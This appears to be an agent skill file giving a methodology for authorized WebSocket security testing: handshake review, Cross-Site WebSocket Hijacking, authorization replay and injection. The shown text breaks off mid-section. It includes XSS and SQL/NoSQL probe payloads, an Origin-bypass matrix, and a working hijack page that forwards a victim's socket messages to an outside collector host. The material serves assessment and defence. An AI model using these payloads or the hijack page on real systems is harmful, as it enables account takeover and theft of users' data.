---
name: offensive-websocket-security
description: WebSocket security testing for authorized assessments: audit the upgrade handshake, prove Cross-Site WebSocket Hijacking, test per-message authorization and injection over live sockets. Use when an application exposes ws:// or wss:// endpoints, real-time channels, or socket-based APIs that need a dedicated security review.
---

# Offensive WebSocket Security

> A WebSocket connection is authenticated once, at an HTTP handshake most stacks barely inspect, and then trusted forever — this skill tests everything that trust decision gets wrong.

## Overview

**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

| Item | Detail |
|---|---|
| Slug | offensive-websocket-security |
| Title | Offensive WebSocket Security |
| Level | Operator |
| Flaw classes | Cross-Site WebSocket Hijacking (CSWSH, CWE-1385); missing or loose `Origin` validation; authentication checked at upgrade but authorization never re-checked per message; session tokens leaked via URL, logs, and subprotocol headers; message-level injection (SQLi, XSS, command injection, NoSQL injection) delivered over socket frames; cleartext `ws://` transport and mixed-content downgrade; framing and masking abuse against lax parsers; `permessage-deflate` decompression bombs (CWE-409); connection, subscription, and message-size denial of service (CWE-770); proxy and CDN trust errors on the handshake (`X-Forwarded-For` spoofing, upgrade mishandling) |
| Spec | RFC 6455 (The WebSocket Protocol, December 2011); RFC 7692 (Compression Extensions for WebSocket — `permessage-deflate`); RFC 8441 (Bootstrapping WebSockets with HTTP/2); WHATWG WebSockets Standard (browser API); OWASP WebSocket Security Cheat Sheet; OWASP WSTG-CLNT-09 (Testing WebSockets) |

WebSocket, defined by RFC 6455, is two protocols wearing one name. The first is an ordinary HTTP/1.1 `GET` request carrying `Upgrade: websocket`, `Connection: Upgrade`, a `Sec-WebSocket-Key`, and `Sec-WebSocket-Version: 13`. The server answers `101 Switching Protocols` with a `Sec-WebSocket-Accept` value, and from the next byte onward the connection is no longer HTTP at all: it is a stream of small binary frames, in both directions, for as long as either side keeps it open. Almost every security failure in this skill lives in the seam between those two protocols — in the few milliseconds where the connection is still HTTP and every HTTP-era control (cookies, `Origin`, CSRF tokens, WAF rules, proxy ACLs) either does or does not get applied, before the channel escapes into a framing layer that none of those controls can see into.

The protocol itself authenticates nobody. RFC 6455 deliberately leaves authentication, origin policy, message-size limits, and per-message authorization to the application. The `Sec-WebSocket-Accept` proof — the base64-encoded SHA-1 of the client's key concatenated with the fixed GUID `258EAFA5-E914-47DA-95CA-C5AB0DC85B11` — proves only that the server speaks WebSocket; it is not a credential and was never designed to be one. A server that wants to know who connected must check something in the handshake (a cookie, a token, a ticket), and a server that wants to keep knowing must re-check as the session ages, because a socket opened at 09:00 may still be live at 17:00, long after the underlying session was revoked, the password changed, or the user's role was reduced.

Three structural facts drive the whole attack surface, and the tester should be able to recite them before touching a target:

1. **The browser attaches cookies to the handshake automatically, and WebSocket is not governed by the Same-Origin Policy.** Any web page, from any origin, can attempt `new WebSocket('wss://target.example/socket')` in a victim's browser. The browser will send the victim's cookies for the target with that handshake. Whether the attempt becomes a fully usable, two-way, authenticated channel depends entirely on whether the server validates the `Origin` header (or demands some other value a cross-site page cannot produce). This asymmetry — CSRF's one-way blindness removed, read *and* write access granted — is Cross-Site WebSocket Hijacking, the flagship class of this skill.
2. **The browser WebSocket API cannot set custom headers.** Page JavaScript gets no `Authorization` header, no arbitrary handshake headers at all. That single API limitation explains the three credential placements seen in the wild — cookies, tokens in the URL query string, and tokens smuggled in the `Sec-WebSocket-Protocol` subprotocol list — each with its own leakage and CSWSH consequences, all testable.
3. **After the upgrade, there are no more requests.** No per-message headers, no per-message cookies, no per-message CSRF token, no HTTP access log lines. Whatever identity and authority the handshake conferred applies to every message for the life of the connection, and whatever a message contains travels straight into application handlers that frequently parse, route, and act on it with none of the validation discipline the same team applies to HTTP parameters. Socket messages reach SQL queries, HTML rendering, template engines, shell commands, and internal services exactly as HTTP parameters do — they are simply less often tested.

The testing stance of this skill follows from those facts. Map every socket endpoint and what it carries. Characterise the handshake precisely: what credential it accepts, what `Origin` policy it enforces, what happens when each element is removed, altered, or replayed. Then work the message layer as an injection and authorization surface in its own right, with two differently-privileged accounts wherever the application allows it, and only then — with explicit written approval — touch the availability classes, which are the easiest to over-claim and the most disruptive to run.

> **The principle:** A finding is complete only when it is demonstrated, not inferred. "No `Origin` header check was observed" is a lead; a cross-origin page, served from a genuinely different origin in a real browser, opening a socket on a test account and reading back that account's data is a finding. "The socket accepts large messages" is a lead; a measured, approved, rate-limited test showing the connection or service degrading at a stated message size is a finding. The sections below are organised to move the tester from lead to proof without skipping the step where the claim becomes evidence.

## When to use

Use this skill when any of the following applies during an authorized assessment:

- The application opens `ws://` or `wss://` connections for chat, notifications, live feeds, collaborative editing, trading, gaming, telemetry, or any other real-time feature.
- Browser traffic, client source code, or framework fingerprints show socket libraries or transports: raw WebSocket, Socket.IO, SignalR, Action Cable, Phoenix Channels, or a GraphQL subscription endpoint.
- A socket handshake is authenticated only by session cookies, with no visible CSRF token, ticket, or `Origin` enforcement — the textbook precondition for CSWSH.
- Tokens appear in socket URLs (`wss://target.example/feed?token=...`), in subprotocol values, or in a first-message authentication frame whose behaviour has not been characterised.
- Socket messages carry user-controlled content into rendering, search, storage, or administration functions — anywhere an HTTP parameter would be tested for injection, a socket field deserves the same test.
- Subscriptions, channels, rooms, or topics can be joined by name or ID supplied by the client, raising the question of whether joining is authorized per subscription or merely per connection.
- Long-lived connections survive events that should end them: logout, password change, account disablement, role reduction, token revocation.
- A fix is being retested: an `Origin` allowlist was added, a handshake ticket was introduced, or per-message authorization was patched, and the tester must verify the control covers every endpoint, sibling subdomain, and protocol variant — not only the reported one.
- The target negotiates `permessage-deflate`, accepts very large or heavily fragmented messages, or places no visible limit on connections or subscriptions per account, and availability testing is explicitly in scope.
- Sockets pass through a reverse proxy, load balancer, or CDN, and the tester needs to verify the upgrade path does not bypass controls applied to ordinary HTTP traffic on the same host.

When NOT to use / what to use instead:

- **GraphQL schema, query, and subscription-depth testing** — the transport parity section of this skill covers only what is specific to carrying GraphQL over a socket (where the token rides, when it is checked, which of the two wire protocols is in use). Query depth, complexity, introspection, and resolver authorization belong to the GraphQL skill.
- **Ordinary HTTP request forgery against forms and endpoints** — that is CSRF testing. CSWSH is covered here because the forgery target is a handshake; once the question is about a normal state-changing HTTP request, use the CSRF methodology.
- **Cross-origin response reading and CORS policy** — CORS governs HTTP response readability and preflights. A permissive CORS policy neither creates nor cures CSWSH; keep the two questions separate.
- **Generic denial-of-service testing** — availability classes appear here only in their socket-specific forms (connection exhaustion, unbounded subscriptions, decompression bombs) and only under explicit approval. Broad volumetric testing is a different engagement type.
- **Server-Side Request Forgery via socket-adjacent endpoints, JWT algorithm attacks, session fixation mechanics** — each has its own dedicated methodology; this skill touches them only where the socket handshake consumes the same token or session.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** WebSocket testing is intrusive in ways that are easy to underestimate, because a single connection is cheap to open and the traffic is nearly invisible to standard HTTP logging. The following rules bind every technique in this skill:

- **Written authorization first.** The engagement scope must name the target application and, ideally, the socket endpoints or the features that use them. A scope that covers "the web application" reasonably includes its sockets on the same host; a scope limited to specific HTTP paths does not automatically include hammering a real-time backend on a different host or port discovered during testing. Confirm before crossing that line.
- **Test accounts only.** CSWSH proofs, authorization tests, and injection tests run against accounts the tester controls — ideally two accounts of different privilege levels created for the engagement. Never hijack, read, or write through a real user's live connection, and never deliver a CSWSH proof-of-concept page to a real user. The victim side of every CSWSH demonstration is the tester, in a second browser profile, logged in as a test account.
- **Availability testing needs its own explicit approval.** Connection exhaustion, slow-client tests, oversized-message tests, decompression bombs, and subscription floods can deny service to real users of a shared real-time backend, and recovery may require restarting stateful infrastructure. Get the approval in writing, agree a ceiling (connections, message size, duration), agree a stop signal and a monitoring contact, and run the smallest test that proves the limit is missing. If approval is not granted, report the missing limits as a configuration observation with the evidence gathered passively — do not prove them actively.
- **Mind the blast radius of broadcast features.** Injecting a test payload into a chat, comment, or activity socket may render that payload for every connected user, not just the tester. Prefer private channels, direct messages to a second test account, or off-peak windows agreed with the client. A stored XSS proof that fires in a support agent's browser during a live engagement is a reportable incident, not a trophy — agree in advance which channels are safe to fire payloads into.
- **Production data discipline.** Socket feeds often carry other users' data by design (presence, activity streams, public rooms). Capture the minimum that proves a finding, redact third-party content from evidence, and do not retain bulk captures of a feed the tester was not authorized to subscribe to — the fact that the server allowed the subscription is the finding; the harvested data is a liability.
- **Respect third-party infrastructure.** Sockets frequently terminate at a separate realtime provider or a CDN edge. Confirm the provider host is in scope before testing it directly; testing the application's own hostname, which proxies to the provider, is normally the in-scope path.
- **Stop conditions.** Stop and contact the client if a test begins degrading the service for others, if a payload propagates further than intended (for example into email digests or mobile push notifications), or if evidence suggests the tester has reached an internal system outside the agreed scope.

## Workflow

```mermaid
flowchart LR
    A["1 · Discover and map the socket surface"] --> B["2 · Handshake security"] --> C["3 · Session and authorization over the socket lifetime"] --> D["4 · Message-layer attacks"] --> E["5 · Transport parity (GraphQL over WebSocket, Socket.IO and similar)"] --> F["6 · Availability and resource limits (approval-gated)"] --> G["7 · Evidence, retest, and reporting"]
```

The assessment runs in seven phases. Phases 1–4 are the core of every engagement and are safe to run wherever socket testing is authorized. Phase 5 depends on the application having a GraphQL subscription surface. Phase 6 requires the separate availability approval described above. Phase 7 turns observations into findings.

### Phase 1 — Discover and map the socket surface

1. **Find the endpoints.** Drive the application in a browser behind an intercepting proxy and record every upgrade: the handshake appears in HTTP history as a `GET` answered `101`, and the message stream appears in the proxy's WebSocket history. Complement this with source review: search shipped JavaScript for `WebSocket(`, `wss://`, `ws://`, `io(`, `graphql-ws`, `subscriptions-transport-ws`, `ActionCable`, `SignalR`, and channel/topic naming patterns.
2. **Inventory supporting endpoints.** Real-time features usually have HTTP satellites: a ticket-issuing endpoint, a presence or history REST API, a file or media channel, a fallback long-polling transport (Socket.IO begins with HTTP polling before upgrading, by design). List them; several findings in this skill are inconsistencies between the socket and its satellites.
3. **Record the handshake contract for each endpoint.** URL and scheme, subprotocol offered and selected, extensions negotiated, credential placement (cookie, query parameter, subprotocol, first message), `Origin` sent by the legitimate client, and any handshake response headers. This record is the baseline every later manipulation is compared against.
4. **Map the message grammar.** For each endpoint, catalogue message types, their schemas as observed, who may send each type, which types trigger server-side actions, which subscriptions exist, and how errors are expressed. Two or three sessions of normal use by two test accounts usually reveal most of the grammar; error messages and client source reveal the rest.

### Phase 2 — Handshake security

5. **Strip and substitute the credential.** Connect with no cookie, an expired cookie, another account's cookie, and a malformed token. Note whether rejection happens at the handshake (HTTP error before `101`) or only later, and whether an unauthenticated socket can still subscribe or send.
6. **Test `Origin` enforcement from a real browser.** Serve a test page from a genuinely different origin, open the socket from that page while logged in as a test account, and record whether the handshake succeeds and whether the resulting channel can read and write. Repeat with the bypass matrix in the CSWSH deep-dive: missing `Origin`, `null` origin, prefix/suffix lookalikes, sibling subdomains, scheme and port variants.
7. **Test handshake header trust.** Where the application appears to make decisions from `X-Forwarded-For` or similar headers (rate limiting, IP allowlists, geo-restrictions), replay the handshake with spoofed values through the normal proxy path and observe whether the decision changes — the pattern behind PortSwigger's handshake-manipulation research.
8. **Check the downgrade and transport questions.** Is `ws://` accepted anywhere the application also serves `wss://`? Is the socket endpoint reachable over plain HTTP on the same host? Does the handshake redirect, and if so, where to?

### Phase 3 — Session and authorization over the socket lifetime

9. **Session lifetime tests.** With a socket open, log the account out elsewhere, change its password, and (with client cooperation) reduce its role or disable it. Record how long the socket continues to receive and send, and whether reconnecting is required before the change takes effect.
10. **Token placement review.** For each credential placement found, check where the value leaks: server and proxy logs for URL tokens, browser history, `Referer` on resources loaded from socket-driven pages, and whether subprotocol-carried tokens are echoed anywhere observable.
11. **Per-message and per-subscription authorization.** As the lower-privileged account, replay every message type and subscription request observed from the higher-privileged account, substituting object IDs, room names, channel names, and user IDs. Record which are accepted. This is the socket equivalent of forced browsing, and it is where the highest-impact findings usually sit.

### Phase 4 — Message-layer attacks

12. **Injection battery per message field.** Treat every client-supplied field of every message type as an HTTP parameter and run the appropriate battery: XSS where the content is rendered anywhere (including other clients, admin consoles, email digests, and mobile apps), SQL and NoSQL injection where it is queried, command and template injection where it is processed, and type-confusion probes (numbers as strings, arrays where scalars are expected, deeply nested JSON) everywhere.
13. **Client-filter bypass.** Where the legitimate client sanitises or encodes input before sending, repeat the payload by intercepting and editing the message in the proxy — PortSwigger's canonical WebSocket lab is exactly this pattern: a filter that lives only in page JavaScript is not a server control.
14. **Protocol-shape abuse.** Send messages that violate the observed grammar: unknown types, missing required fields, oversized fields, duplicate keys in JSON objects, messages sent before any expected authentication message, and operations sent out of order. Record crashes, stack traces, connection drops without error, and — critically — any case where a malformed message is processed as if it came from a different message type or a different user.

### Phase 5 — Transport parity (GraphQL over WebSocket, Socket.IO and similar)

15. **Identify the actual wire protocol and its version**, confirm where its authentication payload rides and when it is validated, and check that operations refused over HTTP are equally refused over the socket. The dedicated section below details the GraphQL case; the same parity questions apply to any RPC-over-socket layer.

### Phase 6 — Availability and resource limits (approval-gated)

16. **Passive limit discovery first.** From documentation, error messages, and normal use, establish what limits the server claims: maximum message size, connections per account or IP, subscriptions per connection, idle timeouts, ping/pong enforcement.
17. **Active verification, smallest proof first.** Only under the separate approval: open connections incrementally to the agreed ceiling, hold slow or idle connections, subscribe up to the agreed count, and send messages up to the agreed size — including one negotiated `permessage-deflate` message with a high expansion ratio if compression is enabled. Stop at the agreed ceiling whether or not the service has degraded; a limit that survives the agreed ceiling is reported as tested-to-ceiling, not as absent.

### Phase 7 — Evidence, retest, and reporting

18. **Assemble proof artefacts.** For each finding keep the handshake capture, the manipulating page or script, the message transcripts from both accounts where relevant, and a server-side confirmation (state changed, data read, action performed) rather than only a client-side impression.
19. **Retest fixes actively.** An `Origin` fix is retested with the full bypass matrix, not the single origin that originally failed. A per-message authorization fix is retested with every message type, not only the reported one. Fixes that move a check from handshake to first message, or from server to client, are regressions wearing a patch's clothes and should be reported as such.

## Techniques

The techniques below are the working set. Each names the condition it tests, the concrete action, and what a positive result looks like. The deep-dive sections that follow expand the classes that need full treatment.

### Handshake manipulation

- **Credential stripping.** Remove each handshake credential in turn (cookie, query token, subprotocol token) and attempt the connection with a raw client. Positive: the socket opens, or opens in a degraded mode that still exposes data or subscriptions.
- **Credential substitution.** Replay account A's handshake with account B's credential, and with credentials captured from a different feature (an API token where a session cookie is expected, a socket ticket reused after its stated lifetime, a ticket issued for one endpoint presented at another). Positive: cross-account or cross-purpose acceptance.
- **`Origin` substitution from a raw client — as a screen, not a proof.** A non-browser client can set any `Origin`, so acceptance proves nothing by itself; rejection of a foreign `Origin` from a raw client, however, tells the tester a check exists and where. The proof test is always the browser test in Phase 2, step 6.
- **Header injection into the handshake.** Add, duplicate, or alter handshake headers the stack may act on: `X-Forwarded-For`, `X-Real-IP`, `Forwarded`, duplicate `Cookie` headers, an `Origin` with embedded whitespace or a trailing slash. Positive: any change in authentication, rate-limit, logging, or routing behaviour attributable to the altered header.
- **Subprotocol confusion.** Offer no subprotocol, an unexpected one, several where the server expects one, or a case-variant. Positive: the server selects a protocol the client did not intend, falls back to a legacy protocol with weaker checks, or echoes attacker content into a context where it is trusted.
- **Extension pressure.** Offer `permessage-deflate` with aggressive parameters, and extensions the legitimate client never offers. Positive: negotiation of compression the application did not intend to expose (see the compression deep-dive), or parser errors that leak stack detail.

### Cross-origin connection (CSWSH proof pattern)

- Host a minimal page on a separate origin that opens the target socket, performs the smallest read or write that demonstrates authenticated access (for example sending the application's "ready" or "history" trigger message, as in PortSwigger's CSWSH lab pattern), and posts received data to a collector the tester controls.
- View the page in a browser logged in as the test victim account. Positive: the collector receives the victim's socket data, or a state change appears in the victim's account, without the victim interacting with the target site at all.
- Record the preconditions alongside the proof: cookie-based handshake auth, the `SameSite` attribute actually set on the session cookie, and the absence of any unpredictable handshake value. A CSWSH claim that omits the `SameSite` posture is incomplete, because `SameSite=Lax` or `Strict` — where the browser actually withholds the cookie on the cross-site handshake — changes the real-world exploitability and the client needs to know which world they are in.

### Authorization replay

- **Cross-account message replay.** Capture every message type sent by the privileged account; replay each, byte-for-byte where possible, over the unprivileged account's socket. Positive: any privileged action accepted, any privileged data returned.
- **Identifier substitution.** Within the tester's own legitimate messages, substitute object IDs, room or channel names, tenant IDs, and recipient user IDs belonging to the other test account. Positive: data returned or actions performed on objects the sending account cannot access over HTTP — parity failures between the HTTP and socket authorization models are the finding, stated exactly that way.
- **Subscription enumeration.** Subscribe to channels named by predictable patterns (user IDs, order IDs, `admin`, tenant slugs) and to wildcard or pattern subscriptions where the broker supports them. Positive: receipt of any event not addressed to the test account.
- **Order and state confusion.** Send action messages before the authentication message, subscribe before the connection is fully established, send a second authentication message mid-session as a different user. Positive: the socket acts under an identity different from the one the handshake established, or under no identity while retaining an earlier one's privileges.

### Injection over the socket

- **Stored and reflected XSS via message content.** Send markup-bearing payloads in every rendered field; verify rendering in every consumer — other web clients, admin and support consoles, moderation queues, email and push renderings of the same content. Socket-delivered chat XSS reaching a support agent's browser is the canonical PortSwigger pattern and remains common because the socket path is excluded from the team's XSS testing habit.
- **Query injection.** Apply SQL and NoSQL probe sets to search, filter, sort, history-retrieval, and presence fields carried in messages. Socket handlers frequently concatenate message fields into queries that the HTTP API would have parameterised.
- **Type and schema confusion.** Where the client sends JSON, send the same field as a different JSON type, as an array, as a nested object, with duplicate keys, with numbers beyond the expected range, and with `null` in place of required values. Positive: server errors revealing internals, authorization checks bypassed because a comparison behaved unexpectedly, or a handler crash that drops other users' connections (note it, do not repeat it without approval).
- **Oversized and malformed payload fields.** Send fields at and beyond plausible limits — long strings, deep nesting, large arrays — watching for silent truncation (which can cut a value into a different meaning), storage of the untruncated value, or error disclosure.

### Session lifetime probes

- **Post-logout socket.** Open a socket, log out in a separate browser context, then continue sending and receiving on the original socket. Positive: any post-logout capability beyond an in-flight message or two.
- **Post-revocation reconnect.** After password change or token revocation, attempt a fresh handshake with the old credential. Positive: acceptance — the handshake credential outlived the event that should have killed it.
- **Concurrent-session questions.** Open sockets from two locations as the same account where the application restricts concurrent HTTP sessions. Positive: the restriction exists on one transport and not the other.

### Starter probe set for message fields

Adapt to the target's grammar; the value is in the *categories*, each of which maps to a sink class in the injection deep-dive. Send each probe in every user-controlled string field, one field at a time, and record the server's in-band response and any rendering in a second client.

```json
{"probe":"xss-basic","value":"<img src=x onerror=alert(document.domain)>"}
{"probe":"xss-attr","value":"\"><svg onload=alert(1)>"}
{"probe":"sqli-error","value":"'"}
{"probe":"sqli-logic","value":"' OR '1'='1"}
{"probe":"nosql-op","value":{"$ne":null}}
{"probe":"type-array","value":["a","b"]}
{"probe":"type-null","value":null}
{"probe":"type-nested","value":{"a":{"b":{"c":1}}}}
{"probe":"num-edge","value":9007199254740993}
{"probe":"num-negative","value":-1}
{"probe":"str-long","value":"<10,000 characters of 'A'>"}
{"probe":"unicode","value":"<invalid-UTF8-and-overlong-encoding probes are frame-level; see the framing deep-dive>"}
{"probe":"log-forge","value":"line one\nline two with a forged log prefix"}
```

Category notes:

- The two XSS probes are *detectors*, not final payloads: if either survives to a rendering consumer unencoded, the finding exists and the engagement's agreed proof payload replaces the detector. Keep `alert(document.domain)`-style proofs in test accounts and test channels only (see the blast-radius rule in Authorization & scope).
- `nosql-op` changes the field's *type* from string to object — it only makes sense where the legitimate client sends a string in that field and the server passes the parsed JSON value into a query builder. A server that schema-validates types rejects it harmlessly, which is itself a useful data point for WS-IN-03.
- `num-edge` uses 2^53 + 1, the first integer JavaScript cannot represent exactly; mismatches between a JavaScript gateway's view of an ID or amount and a backend's view have produced real authorization and accounting differentials. A value that round-trips differently across hops is worth a dedicated follow-up.
- The long-string probe is sent at graduated sizes (1 KB, 10 KB, 100 KB, then toward the documented message limit). Silent truncation is the interesting failure: a value cut mid-way can change meaning — a blocklist match evaded, a filename's extension lost, a signature field shortened into validity elsewhere.
- The log-forge probe matters wherever message content is written to logs or audit trails that humans or SIEM rules later read as structured truth.

## Deep dive: the upgrade handshake — where security is decided

Everything a WebSocket connection will ever be allowed to do is decided in one HTTP request and one HTTP response. After the `101`, there are no headers to inspect, no cookies to refresh, and no standard place for a WAF or an access log to record what happened. Testers who internalise this read handshakes the way other testers read login forms: slowly, header by header, asking of each element *who checked this, and what did they conclude?*

A legitimate handshake, per RFC 6455 §4.1, looks like this:

```http
GET /chat HTTP/1.1
Host: app.example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://app.example.com
Sec-WebSocket-Protocol: chat.v2
Sec-WebSocket-Extensions: permessage-deflate
Cookie: session=9f2c1ab4e7d34001
```

And the acceptance, per RFC 6455 §4.2:

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
Sec-WebSocket-Protocol: chat.v2
Sec-WebSocket-Extensions: permessage-deflate
```

The `Sec-WebSocket-Accept` value above is the RFC's own worked example: base64(SHA-1(`dGhlIHNhbXBsZSBub25jZQ==` + `258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)). Verify it by hand once and the point lands permanently — the value depends only on the client's nonce and a public constant. It authenticates the *protocol*, never the *user*. Any server behaviour that treats a completed handshake as evidence of identity is confused at the root.

Header-by-header, the testable questions are:

- **`Sec-WebSocket-Key` / `Sec-WebSocket-Accept`.** Not a credential. A server that accepts a handshake with a missing or malformed key is not necessarily vulnerable, but it is revealing a non-conformant stack whose other checks deserve suspicion.
- **`Origin`.** Sent by all browsers, set by the browser itself, and unforgeable by page JavaScript (it is a forbidden header in the Fetch model). This is the one handshake element a cross-site page cannot fake, which is why the entire CSWSH defence rests on it. Non-browser clients can send any `Origin` they like — the header is a browser-threat control, not an authentication mechanism, and reports must say so.
- **`Cookie`.** Attached automatically by browsers, including cross-site, subject to the cookie's `SameSite` posture. The handshake is where cookie-based session authentication happens for sockets, whether the developer planned it or not.
- **`Sec-WebSocket-Protocol`.** The client offers a list; the server selects at most one and must echo it or the browser aborts the connection. Because the browser API offers no header control, this list is routinely abused as a credential carrier (deep-dive below) — and because the server must echo exactly one value, token-carrying subprotocols create observable behaviour worth probing.
- **`Sec-WebSocket-Extensions`.** Where `permessage-deflate` gets negotiated. A server that accepts compression offers from any client, with any parameters, has opted into the compression attack surface whether or not its own client uses it.
- **The request path and query string.** Frequently carrying room names, tenant identifiers, or the session token itself. Everything in the URL is logged by default at every hop — the single most reliable token-leak channel in socket systems.
- **Proxy-added headers.** `X-Forwarded-For` and friends arrive at the application only if a proxy added or preserved them. Whether the application trusts them for security decisions is testable from the handshake (Phase 2, step 7) and is a recurring real-world flaw: PortSwigger's handshake-manipulation lab is built on a handshake that trusts a spoofable forwarding header for an IP-based restriction.

Two further handshake behaviours deserve explicit tests. First, **failure shape**: a well-built server rejects a bad handshake with an ordinary HTTP error (`401`, `403`) *before* upgrading, and the tester should confirm that rejected handshakes cannot be coaxed into an upgrade by adding socket headers one at a time to an otherwise failing request. Second, **the HTTP/2 path**: RFC 8441 bootstraps WebSocket over HTTP/2 using an extended `CONNECT` with a `:protocol` pseudo-header instead of `Upgrade`. Stacks that validate `Origin` or credentials in their HTTP/1.1 upgrade handler but route HTTP/2 extended CONNECT through a different code path have shipped parity gaps; where the target negotiates HTTP/2, repeat the key handshake tests over it and compare outcomes.

## Deep dive: Cross-Site WebSocket Hijacking (CSWSH)

CSWSH is the flagship vulnerability class of WebSocket security — formally catalogued as CWE-1385, *Missing Origin Validation in WebSockets*, first described by Christian Schneider in 2013, and still recurring in production software more than a decade later. OWASP's WebSocket Security Cheat Sheet treats it as the primary socket-specific threat, and the CVE record backs that up: CVE-2023-0957 (Gitpod, reported by Snyk Security Labs — insufficient origin validation on WebSocket connections allowing full account takeover), CVE-2024-26135 (MeshCentral, prior to 1.1.21), and CVE-2021-1403 (Cisco IOS XE web UI) are all the same flaw in different products. The tester who can test one class perfectly should make it this one.

### Why it works

Classic CSRF forges a request the attacker cannot read. CSWSH is worse in kind, not just degree, because of three facts acting together:

1. The handshake is an HTTP request, so the browser attaches the victim's cookies to it automatically.
2. WebSocket connections are not subject to the Same-Origin Policy. A page from `https://attacker.example` may open a socket to `wss://target.example` and, if the server accepts the handshake, exchange messages freely — reading responses is the normal operation of the API, not a policy violation.
3. The resulting channel is two-way and persistent. The attacker's script can send messages *as the victim* and read everything the server sends back, for as long as the page stays open.

The preconditions are precise, and a professional report states them explicitly:

- The handshake authenticates **solely** with credentials the browser attaches automatically — in practice, cookies. If the only credential is a token the legitimate client places in a header (impossible for browser page JavaScript, possible for native clients), a subprotocol value an attacker page cannot know, or a first message, a cross-site page has nothing to ride on.
- The handshake contains **no unpredictable value** the server validates — no CSRF token, no single-use ticket, no custom header requirement (a cross-site page cannot add custom headers to a WebSocket handshake at all).
- The server does **not validate `Origin`** against an allowlist, or validates it loosely enough to bypass (next section).
- The session cookie's **`SameSite` posture permits it to ride the cross-site handshake** in the victim population's browsers, or the attacker page can be hosted on a sibling subdomain (same-site, cross-origin), where `SameSite=Lax` and `Strict` do not withhold the cookie. `SameSite` is defence-in-depth here, never the primary control, and the report must record which posture was actually observed rather than assuming a browser default.

### The proof

The minimum convincing proof, mirroring PortSwigger's Web Security Academy CSWSH lab, is:

1. Confirm from the handshake capture that authentication is cookie-only and no unpredictable value is present.
2. Serve a page from a different registrable domain (not a subdomain of the target, for the primary proof) containing a script that opens the socket, sends the application's trigger message if one exists (many chat and history features expose a "ready" or "load history" message), and forwards every received message to a tester-controlled collector.
3. In a separate browser profile, log in as the victim test account, then visit the proof page.
4. Show the collector receiving the victim's socket data — chat history, notifications, account data, whatever the channel carries — and, where the channel allows writes, show a state change in the victim account caused by a message the proof page sent.

A minimal proof page (adapt the URL and trigger to the target's grammar; the collector receives the exfiltrated messages):

```html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>CSWSH proof</title></head>
<body>
<script>
  var collector = 'https://collector.example.net/log';
  var ws = new WebSocket('wss://app.example.com/chat');
  ws.onopen = function () {
    ws.send('READY');
  };
  ws.onmessage = function (event) {
    fetch(collector, { method: 'POST', mode: 'no-cors', body: event.data });
  };
</script>
</body>
</html>
```

Note what the proof does *not* require: no script execution on the target origin, no stolen token, no user interaction beyond visiting a page. If any of those was needed, the finding is something else (usually XSS) and should be reported as such.

### Impact reasoning

Rate CSWSH by what the channel carries, not by the class name. A hijacked socket over a presence feed may expose only online status. A hijacked socket over a support-chat channel exposes conversation history and lets the attacker impersonate the victim to support staff — in PortSwigger's lab, the exfiltrated history contains credentials that complete an account takeover. A hijacked socket over a trading, administration, or collaboration channel can be equivalent to session hijacking with a longer fuse. State the demonstrated read set and write set concretely; "full two-way interaction in the victim's authenticated context, demonstrated read of X and write of Y" is the sentence the client needs.

## Deep dive: origin validation failures

Where an `Origin` check exists, it is frequently wrong in enumerable ways. Test the full matrix from a browser context (the raw-client screen in Phase 2 tells you a check exists; the browser matrix tells you whether it works). Each row below is a distinct, observed failure pattern — record exactly which rows the target accepts.

| # | `Origin` sent (target allows `https://app.example.com`) | Failure pattern it detects |
|---|---|---|
| 1 | Header absent entirely | Check skipped when the header is missing instead of failing closed |
| 2 | `null` | Serialised origin of sandboxed frames, redirects, and `file://` pages accepted as a value instead of rejected |
| 3 | `https://attacker.example` | No check at all (baseline CSWSH) |
| 4 | `https://app.example.com.attacker.example` | Prefix/substring matching: allowed value appears at the start |
| 5 | `https://attackerapp.example.com` | Suffix matching without a dot boundary |
| 6 | `https://evilapp.example.com` | `endsWith` on the host string rather than exact comparison |
| 7 | `https://sub.app.example.com` (uncontrolled sibling) | Allowlist silently covers all subdomains, including ones with weaker security or user content |
| 8 | `http://app.example.com` | Scheme ignored; the insecure origin of the same host is trusted |
| 9 | `https://app.example.com:8443` | Port ignored where a different application serves that port |
| 10 | `https://app.example.com/` (trailing slash) | Non-canonical comparison — browsers never send a trailing slash, so acceptance here signals a hand-rolled parser whose other rows deserve attention |
| 11 | `https://APP.EXAMPLE.COM` | Case handling inconsistent between the check and the routing layer |
| 12 | Two `Origin` headers, or one duplicated with different values | Stack reads the first, the check reads the last (or vice versa) |

Three interpretation rules keep reports honest:

- **A non-browser client can always set `Origin` arbitrarily.** Acceptance of rows above from `websocat` or a script is a screening result. Browser confirmation matters because the browser is the CSWSH delivery vehicle; conversely, if the application's real clients are all non-browser, `Origin` is not a meaningful control at all and the assessment should pivot to the credential itself.
- **Reflect-and-allow is a distinct finding.** Some servers echo back whatever `Origin` arrived and treat the connection as same-origin (a pattern borrowed from misapplied CORS logic). If the handshake succeeds with *every* row, the check is decorative regardless of what the code claims to do.
- **Check where the check runs.** In proxied deployments the `Origin` decision may happen at the edge for one path and at the origin server for another; sibling socket endpoints (`/chat`, `/notifications`, `/admin-feed`) routinely disagree. The matrix is per-endpoint, not per-application.

## Deep dive: authentication and authorization — upgrade time vs message time

The defining design error of socket systems is treating the handshake as the last security decision. It produces four testable gaps.

### Gap 1: authenticated connection, unauthorized messages

The server verifies *who* connected and then trusts every message that connection sends. Administrative message types, other users' object IDs, and privileged subscriptions are accepted because they arrived on an authenticated socket. Test with the authorization replay techniques above; the fix is per-message (and per-subscription) authorization against the connection's identity, and the report should name the specific message types that lacked it.

### Gap 2: identity bound to the wrong thing

Some stacks bind identity to the connection's first message, to a client-supplied field (`{"userId": 123}` sent by the client and believed), or to a value in the URL the client can choose. Send a handshake as account A and a first message claiming account B's identifier; subscribe using B's channel names on A's connection. Any acceptance is an authentication bypass, not a mere authorization gap, and should be worded that way.

### Gap 3: the long-lived session problem

HTTP sessions get re-evaluated on every request; socket sessions are evaluated once. Concretely test:

